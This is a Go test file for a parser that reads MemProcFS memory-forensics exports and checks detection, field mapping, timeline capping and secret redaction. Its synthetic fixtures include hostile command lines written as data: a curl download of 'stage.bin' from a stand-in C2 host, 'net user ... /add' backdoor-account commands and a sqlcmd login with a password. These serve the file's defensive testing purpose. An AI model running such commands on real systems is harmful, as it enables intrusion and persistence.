package memprocfs

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func writeTempFile(t *testing.T, name, content string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		t.Fatalf("write %s: %v", name, err)
	}
	return p
}

func TestDetectAndContentConfirmation(t *testing.T) {
	p := New()

	for _, rel := range []string{
		"findevil.txt",
		"forensic/findevil.txt",
		"forensic/findevil.csv",
		"forensic/csv/process.csv",
		"forensic/csv/net.csv",
		"forensic/csv/services.csv",
		"forensic/csv/timeline_all.csv",
		`C:\memdump\forensic\PROCESS.CSV`,
	} {
		if !p.Detect(rel) {
			t.Errorf("Detect(%q) = false, want true", rel)
		}
	}

	for _, rel := range []string{
		"notes.txt",
		"processes.csv",
		"network.csv",
		"evtx_output.csv",
	} {
		if p.Detect(rel) {
			t.Errorf("Detect(%q) = true, want false", rel)
		}
	}

	validHeaders := map[string]string{
		"findevil.txt": "#    PID Process          Type                 Address          End              Description\n=============================================================================================\n",
		"findevil.csv": "PID,Process,Type,Start,End,Description\n",
		"process.csv":  "PID,PPID,Process,EPROCESS,DTB,User,SID,Session,Wow64,State,CreateTime,ExitTime,FullPath,UserPath,CmdLine\n",
		"process_alt":  "PID,PPID,Process,CreateTime,UserPath,CmdLine\n",
		"net.csv":      "PID,Process,Proto,State,Src-Addr,Src-Port,Dst-Addr,Dst-Port,Time,Object,Text\n",
		"services.csv": "Ordinal,PID,State,StartType,ServiceName,DisplayName,ImagePath,User,Object\n",
		"timeline.csv": "Time,Type,Action,PID,Value32,Value64,Text\n",
	}
	for name, hdr := range validHeaders {
		if !p.ConfirmContent([]byte(hdr)) {
			t.Errorf("ConfirmContent(%s) = false, want true", name)
		}
	}

	// Renamed files detected purely by content.
	for name, hdr := range map[string]string{
		"renamed_findevil.txt": validHeaders["findevil.txt"],
		"renamed_findevil.csv": validHeaders["findevil.csv"],
		"renamed_process.csv":  validHeaders["process.csv"],
		"renamed_timeline.csv": validHeaders["timeline.csv"],
	} {
		if !p.DetectContent([]byte(hdr)) {
			t.Errorf("DetectContent(%s) = false, want true", name)
		}
	}

	// Negative ConfirmContent & DetectContent cases: non-MemProcFS CSVs must NEVER be claimed.
	rejected := map[string][]byte{
		"powershell_get_process": []byte("Handles,NPM,PM,WS,CPU,Id,SI,ProcessName\n120,12,1024,4096,0.5,4120,1,notepad\n"),
		"generic_process_csv":    []byte("PID,PPID,Name,CmdLine,CreateTime\n4120,1000,cmd.exe,cmd.exe /c whoami,2026-01-01T00:00:00Z\n"),
		"velociraptor_process":   []byte("Pid,Ppid,Name,CommandLine,Exe,Username\n4120,1000,cmd.exe,cmd.exe,C:\\Windows\\System32\\cmd.exe,synth_user\n"),
		"powershell_net_tcp":     []byte("Protocol,LocalAddress,LocalPort,RemoteAddress,RemotePort,State,OwningProcess\nTCP,192.0.2.10,49152,198.51.100.44,443,Established,4120\n"),
		"powershell_get_service": []byte("Name,DisplayName,Status,StartType,ServiceName\nSpooler,Print Spooler,Running,Automatic,Spooler\n"),
		"wmic_service_csv":       []byte("Name,DisplayName,PathName,StartMode,State,ProcessId\nSpooler,Print Spooler,C:\\Windows\\System32\\spoolsv.exe,Auto,Running,1200\n"),
		"plaso_timeline_csv":     []byte("date,time,timezone,MACB,source,sourcetype,type,user,host,short,desc\n2026-01-01,00:00:00,UTC,MACB,FILE,NTFS,Creation Time,-,synth-host,test,test\n"),
		"kape_timeline_csv":      []byte("Timestamp,Source,Host,Message\n2026-01-01T00:00:00Z,EVTX,synth-host,Process created\n"),
		"random_text":            []byte("This is an ordinary text file discussing process IDs and addresses.\n"),
		"empty":                  []byte(""),
		"binary_with_nul":        []byte("PID,PPID,Process,EPROCESS\x00binary\n"),
	}
	for name, hdr := range rejected {
		if p.ConfirmContent(hdr) {
			t.Errorf("ConfirmContent(%s) = true, want false", name)
		}
		if p.DetectContent(hdr) {
			t.Errorf("DetectContent(%s) = true, want false", name)
		}
	}
}

func TestParseFindEvilTextAndCSV(t *testing.T) {
	txt := strings.Join([]string{
		"#    PID Process          Type                 Address          End              Description",
		"==========================================================================================================",
		"0000 4120 svchost.exe      PE_INJECT            000001e4a2000000 000001e4a2040000 Private executable PE header",
		"0001 5512 powershell.exe   YARA_HIT             00007ff712340000 00007ff712350000 rule=SyntheticBeacon_Rule matched in private VAD",
		"0002 6044 rundll32.exe     PROC_HOLLOW          00007ff600100000 00007ff600180000 Image section mismatch with disk",
		"0003 4    System           DRIVER_UNLINKED      fffff80412340000 fffff80412350000 Unlinked kernel module in pool",
	}, "\n") + "\n"

	path := writeTempFile(t, "findevil.txt", txt)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse(findevil.txt): %v", err)
	}
	if len(res.Events) != 4 || len(res.Raw) != 4 {
		t.Fatalf("got %d events / %d raw, want 4/4", len(res.Events), len(res.Raw))
	}

	ev0 := res.Events[0]
	if ev0.EventType != model.EventMemoryFindEvilHit {
		t.Errorf("ev0.EventType = %q, want %q", ev0.EventType, model.EventMemoryFindEvilHit)
	}
	if ev0.ArtifactType != model.ArtifactMemProcFS || ev0.Parser != "memprocfs@1" {
		t.Errorf("ev0 provenance = (%q, %q)", ev0.ArtifactType, ev0.Parser)
	}
	if ev0.PID != 4120 || ev0.ProcessName != "svchost.exe" {
		t.Errorf("ev0 process = (%d, %q)", ev0.PID, ev0.ProcessName)
	}
	if ev0.Extra["evidence_kind"] != "memory" || ev0.Extra["memory_source"] != "memprocfs.findevil" {
		t.Errorf("ev0 memory metadata = %+v", ev0.Extra)
	}
	if ev0.Extra["findevil_type"] != "PE_INJECT" || ev0.Extra["address"] != "0x000001e4a2000000" || ev0.Extra["end_address"] != "0x000001e4a2040000" {
		t.Errorf("ev0 findevil fields = %+v", ev0.Extra)
	}
	if ev0.Extra["claim_note"] == "" {
		t.Errorf("ev0 missing claim_note")
	}

	ev1 := res.Events[1]
	if ev1.Extra["findevil_type"] != "YARA_HIT" || ev1.Extra["rule_name"] != "SyntheticBeacon_Rule" {
		t.Errorf("ev1 YARA fields = %+v", ev1.Extra)
	}

	// CSV variant with Start/End columns.
	csvData := strings.Join([]string{
		"PID,Process,Type,Start,End,Description",
		"7100,explorer.exe,SLEEPING_BEACON,0x0000021000000000,0x0000021000020000,RX region toggled during sleep",
		"7200,lsass.exe,YARA_HIT,0x00007ff900000000,0x00007ff900010000,SyntheticCredDumpRule detected in memory",
	}, "\n") + "\n"
	csvPath := writeTempFile(t, "findevil.csv", csvData)
	csvRes, err := New().Parse(csvPath)
	if err != nil {
		t.Fatalf("Parse(findevil.csv): %v", err)
	}
	if len(csvRes.Events) != 2 {
		t.Fatalf("findevil.csv got %d events, want 2", len(csvRes.Events))
	}
	if csvRes.Events[0].Extra["findevil_type"] != "SLEEPING_BEACON" {
		t.Errorf("csv ev0 type = %q", csvRes.Events[0].Extra["findevil_type"])
	}
	if csvRes.Events[1].Extra["rule_name"] != "SyntheticCredDumpRule" {
		t.Errorf("csv ev1 rule_name = %q, want SyntheticCredDumpRule", csvRes.Events[1].Extra["rule_name"])
	}
}

func TestParseProcessCSV(t *testing.T) {
	csvData := strings.Join([]string{
		"PID,PPID,Process,EPROCESS,DTB,User,SID,Session,Wow64,State,CreateTime,ExitTime,FullPath,UserPath,CmdLine",
		`4120,1024,powershell.exe,ffffb20100112200,00000001a2000000,SYNTH\analyst,S-1-5-21-1001,1,False,Running,2026-03-10 14:22:11 UTC,,C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe,C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe,"powershell.exe -NoP -Command Write-Output ok"`,
		`4888,4120,cmd.exe,ffffb20100334400,00000001a3000000,,S-1-5-18,0,True,Exited,2026-03-10 14:23:00 UTC,2026-03-10 14:23:05 UTC,,C:\Windows\SysWOW64\cmd.exe,cmd.exe /c whoami`,
		`4999,4120,helper.exe,ffffb20100556600,00000001a4000000,SYNTH\analyst,S-1-5-21-1001,1,False,Running,1601-01-01 00:00:00 UTC,,C:\ProgramData\helper.exe,,helper.exe`,
	}, "\n") + "\n"

	path := writeTempFile(t, "process.csv", csvData)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse(process.csv): %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3", len(res.Events))
	}

	ev0 := res.Events[0]
	wantTS := time.Date(2026, 3, 10, 14, 22, 11, 0, time.UTC)
	if ev0.EventType != model.EventProcessCreate {
		t.Errorf("ev0.EventType = %q, want %q", ev0.EventType, model.EventProcessCreate)
	}
	if !ev0.Timestamp.Equal(wantTS) {
		t.Errorf("ev0.Timestamp = %v, want %v", ev0.Timestamp, wantTS)
	}
	if ev0.PID != 4120 || ev0.PPID != 1024 || ev0.ProcessName != "powershell.exe" {
		t.Errorf("ev0 identity = (%d, %d, %q)", ev0.PID, ev0.PPID, ev0.ProcessName)
	}
	if ev0.User != `SYNTH\analyst` {
		t.Errorf("ev0.User = %q", ev0.User)
	}
	if ev0.Extra["evidence_kind"] != "memory" || ev0.Extra["memory_source"] != "memprocfs.process" {
		t.Errorf("ev0 extra = %+v", ev0.Extra)
	}
	if ev0.Extra["session"] != "1" || ev0.Extra["eprocess"] != "0xffffb20100112200" || ev0.Extra["wow64"] != "False" {
		t.Errorf("ev0 kernel fields = %+v", ev0.Extra)
	}

	ev1 := res.Events[1]
	if ev1.User != "S-1-5-18" || ev1.Extra["exit_time"] != "2026-03-10T14:23:05Z" {
		t.Errorf("ev1 user/exit = (%q, %q)", ev1.User, ev1.Extra["exit_time"])
	}
	if ev1.ProcessPath != `C:\Windows\SysWOW64\cmd.exe` {
		t.Errorf("ev1 fallback ProcessPath = %q", ev1.ProcessPath)
	}

	ev2 := res.Events[2]
	if !ev2.Timestamp.IsZero() {
		t.Errorf("ev2 1601 placeholder should be zero timestamp, got %v", ev2.Timestamp)
	}
	if res.Coverage == nil || res.Coverage.Undated != 1 {
		t.Errorf("coverage undated = %+v, want 1", res.Coverage)
	}
}

func TestParseNetCSV(t *testing.T) {
	csvData := strings.Join([]string{
		"PID,Process,Proto,State,Src-Addr,Src-Port,Dst-Addr,Dst-Port,Time,Object,Text",
		"4120,svchost.exe,TCPv4,ESTABLISHED,192.0.2.10,49152,198.51.100.44,443,2026-03-10 14:25:00 UTC,ffffa10000110000,outbound c2",
		"1200,lsass.exe,TCPv4,LISTENING,0.0.0.0,49664,0.0.0.0,0,2026-03-10 14:00:00 UTC,ffffa10000220000,",
		"5500,beacon.exe,TCPv6,ESTABLISHED,[2001:db8::10]:50100,,[2001:db8::99]:8443,,,ffffa10000330000,",
		"6100,udp_agent.exe,UDPv4,CLOSED,192.0.2.10,5353,*,0,,ffffa10000440000,",
	}, "\n") + "\n"

	path := writeTempFile(t, "net.csv", csvData)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse(net.csv): %v", err)
	}
	if len(res.Events) != 4 {
		t.Fatalf("got %d events, want 4", len(res.Events))
	}

	ev0 := res.Events[0]
	if ev0.EventType != model.EventNetworkConnection {
		t.Errorf("ev0.EventType = %q, want %q", ev0.EventType, model.EventNetworkConnection)
	}
	if ev0.NetworkSource != "192.0.2.10" || ev0.NetworkDest != "198.51.100.44" || ev0.NetworkDestPort != 443 {
		t.Errorf("ev0 endpoints = (%q -> %q:%d)", ev0.NetworkSource, ev0.NetworkDest, ev0.NetworkDestPort)
	}
	if ev0.Extra["evidence_kind"] != "memory" || ev0.Extra["memory_source"] != "memprocfs.net" || ev0.Extra["protocol"] != "TCPv4" || ev0.Extra["state"] != "ESTABLISHED" || ev0.Extra["local_port"] != "49152" {
		t.Errorf("ev0 extra = %+v", ev0.Extra)
	}

	ev1 := res.Events[1]
	if ev1.EventType != model.EventNetworkListener {
		t.Errorf("ev1.EventType = %q, want %q", ev1.EventType, model.EventNetworkListener)
	}
	if ev1.NetworkDest != "" || ev1.NetworkDestPort != 0 {
		t.Errorf("listener should have empty dest, got %q:%d", ev1.NetworkDest, ev1.NetworkDestPort)
	}

	ev2 := res.Events[2]
	if ev2.EventType != model.EventNetworkConnection || ev2.NetworkSource != "2001:db8::10" || ev2.NetworkDest != "2001:db8::99" || ev2.NetworkDestPort != 8443 {
		t.Errorf("ev2 IPv6 split = (%q -> %q:%d, type=%q)", ev2.NetworkSource, ev2.NetworkDest, ev2.NetworkDestPort, ev2.EventType)
	}

	ev3 := res.Events[3]
	if ev3.EventType != model.EventNetworkListener {
		t.Errorf("ev3 wildcard remote should be listener, got %q", ev3.EventType)
	}
}

func TestParseServicesCSV(t *testing.T) {
	csvData := strings.Join([]string{
		"Ordinal,PID,State,StartType,ServiceName,DisplayName,ImagePath,User,Object",
		`12,2400,SERVICE_RUNNING,SERVICE_AUTO_START,SynthUpdater,Synthetic Updater Service,C:\ProgramData\updater\svc.exe -run,LocalSystem,ffffa20000110000`,
		`13,0,SERVICE_STOPPED,SERVICE_DEMAND_START,SynthDriver,Synthetic Kernel Driver,\SystemRoot\System32\drivers\synthdrv.sys,,ffffa20000220000`,
	}, "\n") + "\n"

	path := writeTempFile(t, "services.csv", csvData)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse(services.csv): %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}

	ev0 := res.Events[0]
	if ev0.EventType != model.EventMemoryService {
		t.Errorf("ev0.EventType = %q, want %q", ev0.EventType, model.EventMemoryService)
	}
	if ev0.PID != 2400 || ev0.User != "LocalSystem" {
		t.Errorf("ev0 pid/user = (%d, %q)", ev0.PID, ev0.User)
	}
	if ev0.Extra["evidence_kind"] != "memory" || ev0.Extra["memory_source"] != "memprocfs.services" {
		t.Errorf("ev0 extra memory = %+v", ev0.Extra)
	}
	if ev0.Extra["service_name"] != "SynthUpdater" || ev0.Extra["display_name"] != "Synthetic Updater Service" ||
		ev0.Extra["start_type"] != "SERVICE_AUTO_START" || ev0.Extra["state"] != "SERVICE_RUNNING" ||
		ev0.Extra["binary_path"] != `C:\ProgramData\updater\svc.exe -run` {
		t.Errorf("ev0 service fields = %+v", ev0.Extra)
	}
}

func TestParseTimelineCSVAndPrioritizationCap(t *testing.T) {
	csvData := strings.Join([]string{
		"Time,Type,Action,PID,Value32,Value64,Text",
		`2026-03-10 14:20:00 UTC,PROC,CRE,4120,0,0,C:\Windows\System32\cmd.exe /c whoami`,
		`2026-03-10 14:20:05 UTC,NET,CRE,4120,0,0,TCPv4 192.0.2.10:49152 -> 203.0.113.77:8443 [ESTABLISHED] svchost.exe`,
		`2026-03-10 14:20:10 UTC,SVC,MOD,2400,0,0,SynthSvc [C:\ProgramData\synth.exe]`,
		`2026-03-10 14:20:15 UTC,REG,MOD,0,0,0,\Registry\Machine\Software\Microsoft\Windows\CurrentVersion\Run\Updater`,
		`2026-03-10 14:20:20 UTC,TASK,CRE,0,0,0,\SyntheticTask`,
		`2026-03-10 14:20:25 UTC,NTFS,CRE,0,0,0,\Users\analyst\AppData\Local\Temp\stage.bin`,
	}, "\n") + "\n"

	path := writeTempFile(t, "timeline_all.csv", csvData)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse(timeline_all.csv): %v", err)
	}
	if len(res.Events) != 6 {
		t.Fatalf("got %d events, want 6", len(res.Events))
	}

	wantTypes := []string{
		model.EventProcessCreate,
		model.EventNetworkConnection,
		model.EventMemoryService,
		model.EventMemoryFile,
		model.EventMemoryFile,
		model.EventMemoryFile,
	}
	for i, want := range wantTypes {
		ev := res.Events[i]
		if ev.EventType != want {
			t.Errorf("row %d: EventType = %q, want %q", i, ev.EventType, want)
		}
		if ev.Extra["evidence_kind"] != "memory" || ev.Extra["memory_source"] != "memprocfs.timeline" {
			t.Errorf("row %d: extra = %+v", i, ev.Extra)
		}
		if ev.Extra["timeline_type"] == "" || ev.Extra["timeline_action"] == "" {
			t.Errorf("row %d: missing timeline_type/action: %+v", i, ev.Extra)
		}
	}

	netEv := res.Events[1]
	if netEv.NetworkSource != "192.0.2.10" || netEv.NetworkDest != "203.0.113.77" || netEv.NetworkDestPort != 8443 || netEv.ProcessName != "svchost.exe" {
		t.Errorf("timeline NET parsing = (%q -> %q:%d proc=%q)", netEv.NetworkSource, netEv.NetworkDest, netEv.NetworkDestPort, netEv.ProcessName)
	}

	regEv := res.Events[3]
	if regEv.RegistryPath == "" {
		t.Errorf("timeline REG event missing RegistryPath")
	}

	// Prioritization + 5,000 cap test: 5,200 NTFS rows followed by 20 high-signal rows.
	var sb strings.Builder
	sb.WriteString("Time,Type,Action,PID,Value32,Value64,Text\n")
	for i := 0; i < 5200; i++ {
		fmt.Fprintf(&sb, "2026-03-10 14:00:00 UTC,NTFS,MOD,0,0,0,\\Windows\\Temp\\noise_%05d.tmp\n", i)
	}
	for i := 0; i < 20; i++ {
		fmt.Fprintf(&sb, "2026-03-10 14:30:00 UTC,PROC,CRE,%d,0,0,C:\\ProgramData\\high_%02d.exe\n", 8000+i, i)
	}
	bigPath := writeTempFile(t, "timeline_all.csv", sb.String())
	bigRes, err := New().Parse(bigPath)
	if err != nil {
		t.Fatalf("Parse(large timeline_all.csv): %v", err)
	}
	if len(bigRes.Events) != maxTimelineEvents {
		t.Fatalf("got %d events, want cap %d", len(bigRes.Events), maxTimelineEvents)
	}
	if bigRes.Coverage == nil || bigRes.Coverage.LimitReached {
		t.Fatalf("priority cap must not set LimitReached: %+v", bigRes.Coverage)
	}
	highCount := 0
	for _, ev := range bigRes.Events {
		if ev.Extra["timeline_type"] == "PROC" {
			highCount++
		}
	}
	if highCount != 20 {
		t.Errorf("preserved %d high-signal PROC events, want all 20", highCount)
	}
}

func TestSecretRedactionAcrossAllSubformats(t *testing.T) {
	secrets := []string{
		"SynthProcSecret99!",
		"SynthUrlSecret88",
		"SynthFindEvilPass77!",
		"SynthSvcSecret66!",
		"SynthTimelineSql55!",
	}

	cases := []struct {
		name    string
		content string
	}{
		{
			name: "process.csv",
			content: "PID,PPID,Process,EPROCESS,CreateTime,CmdLine\n" +
				`4120,1000,net.exe,ffffb20100112200,2026-03-10 14:22:11 UTC,"net user synth_admin SynthProcSecret99! /add"` + "\n" +
				`4121,1000,curl.exe,ffffb20100112300,2026-03-10 14:22:12 UTC,"curl https://synth_user:SynthUrlSecret88@c2.example.com/stage.bin"` + "\n",
		},
		{
			name: "findevil.txt",
			content: "#    PID Process          Type                 Address          End              Description\n" +
				"==================================================================================================\n" +
				"0000 4120 cmd.exe          PE_INJECT            000001e4a2000000 000001e4a2040000 net user backup_acct SynthFindEvilPass77! /add\n",
		},
		{
			name: "services.csv",
			content: "Ordinal,PID,State,StartType,ServiceName,DisplayName,ImagePath,User,Object\n" +
				`1,2400,SERVICE_RUNNING,SERVICE_AUTO_START,SynthSvc,Synthetic Service,"C:\ProgramData\svc.exe Password=SynthSvcSecret66!",LocalSystem,ffffa20000110000` + "\n",
		},
		{
			name: "timeline_all.csv",
			content: "Time,Type,Action,PID,Value32,Value64,Text\n" +
				`2026-03-10 14:25:00 UTC,PROC,CRE,5000,0,0,"sqlcmd.exe -S 192.0.2.50 -U sa -P SynthTimelineSql55!"` + "\n",
		},
	}

	for _, tc := range cases {
		p := writeTempFile(t, tc.name, tc.content)
		res, err := New().Parse(p)
		if err != nil {
			t.Fatalf("Parse(%s): %v", tc.name, err)
		}
		if len(res.Events) == 0 {
			t.Fatalf("%s produced 0 events", tc.name)
		}
		redactedMarkerSeen := false
		for i, ev := range res.Events {
			raw := res.Raw[i].Raw
			joined := ev.CommandLine + " " + ev.FilePath + " " + raw
			for _, v := range ev.Extra {
				joined += " " + v
			}
			if strings.Contains(joined, "<redacted>") {
				redactedMarkerSeen = true
			}
			for _, sec := range secrets {
				if strings.Contains(joined, sec) {
					t.Errorf("%s leaked secret %q in event/raw: %s", tc.name, sec, joined)
				}
			}
		}
		if !redactedMarkerSeen {
			t.Errorf("%s expected <redacted> marker in parsed output", tc.name)
		}
	}
}
